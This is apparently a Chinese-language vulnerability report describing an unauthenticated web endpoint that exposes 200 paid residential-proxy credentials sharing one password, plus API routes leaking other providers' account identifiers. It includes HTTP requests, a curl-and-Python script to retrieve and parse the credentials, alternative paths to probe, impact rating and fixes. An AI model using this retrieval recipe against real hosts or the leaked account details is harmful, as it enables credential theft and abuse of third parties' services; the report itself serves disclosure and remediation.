# /default-proxies.json 匿名回吐 200 组上游住宅代理账号

## 一、形态
```http
GET /default-proxies.json HTTP/1.1
Host: <target>:8790
```
```http
HTTP/1.1 200 OK
Content-Type: application/json
Content-Length: 21717
```
```json
{"checkout_proxies":[
   "http://ctnh1194718-region-JP-sid-DKBtWRWC-t-60:<8字符明文口令>@us.arxlabs.io:3010",
   ... // 共 100 条
 ],
 "provider_proxies":[
   ... // 共 100 条，同形态
 ]}
```

## 二、统计结论（实测）
| 维度 | 值 |
|---|---|
| 总条数 | 200（checkout 100 + provider 100） |
| 含 `user:pass@` | 200 / 200 |
| 唯一 username | 200（`ctnh1194718-region-{JP×100,IN×100}-sid-<8位>-t-60`） |
| 唯一 password | **1**（8 字符明文，全池共用） |
| host | 全部 `us.arxlabs.io:3010` |

⇒ **口令复用**：拿到任意一条即等于拿到整个 200 条池的认证能力，差异只在 `region-XX` 与 `sid-XXXXXXXX`（会话粘性、地理出口）。

## 三、同站另两套代理的账号标识（口令被掩码）
```http
GET /api/proxy-status          → 200 / 2,176B
{"ok":false,"proxy":"http://B_87916_JP___60_2jDUWOiW:***@gate2.ipweb.cc:7778",
 "engine":"requests","country":"","error":"ipinfo: ... NameResolutionError(...gate2.ipweb.cc...)"}

GET /api/proxy-success-rates   → 200 / 25,004B
{"ok":true,"items":[{"stage":"approval","region":"MX",
  "proxy":"http://client-tt2162652_area-MX_life-60_session-oYUB4zoYcd:***@proxy.iproyal.net:9000",
  "success":4,"failure":0,"total":4,"success_rate":1.0,...}]}
```
⇒ 泄露三套真实第三方付费代理服务（arxlabs / ipweb / iproyal）的**用户名、会话 ID、区域、网关端口**。
arxlabs 一套口令明文；另两套服务端做了 `***` 掩码，只剩标识泄露。

## 四、复现脚本
```bash
H=http://<target>:8790
curl -sS --noproxy '*' -o proxies.json -w '%{http_code} %{size_download}\n' "$H/default-proxies.json"
python3 - <<'EOF'
import json, re
d = json.load(open('proxies.json'))
allp = d.get('checkout_proxies', []) + d.get('provider_proxies', [])
users, pw, hosts = set(), set(), set()
for p in allp:
    m = re.match(r'^[a-z]+://([^:]+):([^@]+)@([^/]+)', p)
    if m: users.add(m.group(1)); pw.add(m.group(2)); hosts.add(m.group(3))
print(len(allp), len(users), len(pw), hosts)
EOF
# 期望：200 200 1 {'us.arxlabs.io:3010'}
```

## 五、失败常见原因
- 404 → 该实例未放这份 JSON；试 `/default-proxies`、`/proxies.json`、`/api/proxies`
- 只回 3~5 条 → 可能是演示默认值；仍属泄露，但影响面按实际条数重算
- username 有、password 显示 `***` → 只剩账号标识泄露，降级 low
- 走代理拿到空包/被改写 → `--noproxy '*'`；uvicorn 直出，无需 Host 头
- 需要 Basic 的代理环境裸 `--proxy` 会 407

## 六、影响与定级
- 直接泄露第三方付费代理的完整认证材料 → 可耗尽他人配额、借他人出口规避溯源
- 与同站 54 条无鉴权路由（运行态/逐代理台账）叠加 → 先看台账挑高质量代理，再取明文凭据，影响面放大
- 本项目按 medium 定（凭据真实可用，但属第三方基础设施、非站方业务数据）
- 修复：静态凭据文件移出 webroot；代理凭据由服务端代持，前端/匿名端只给抽象 ID；对 `/default-proxies.json` 与 `/api/proxy-*` 统一加鉴权 + 字段裁剪

## 七、纪律
- 本条凭据一律掩码；不要用泄露口令批量登录上游服务（易被判滥用/撞库）
- 若需证明"可用"，只取 1 条做一次出口 IP 回显验证，然后立即停止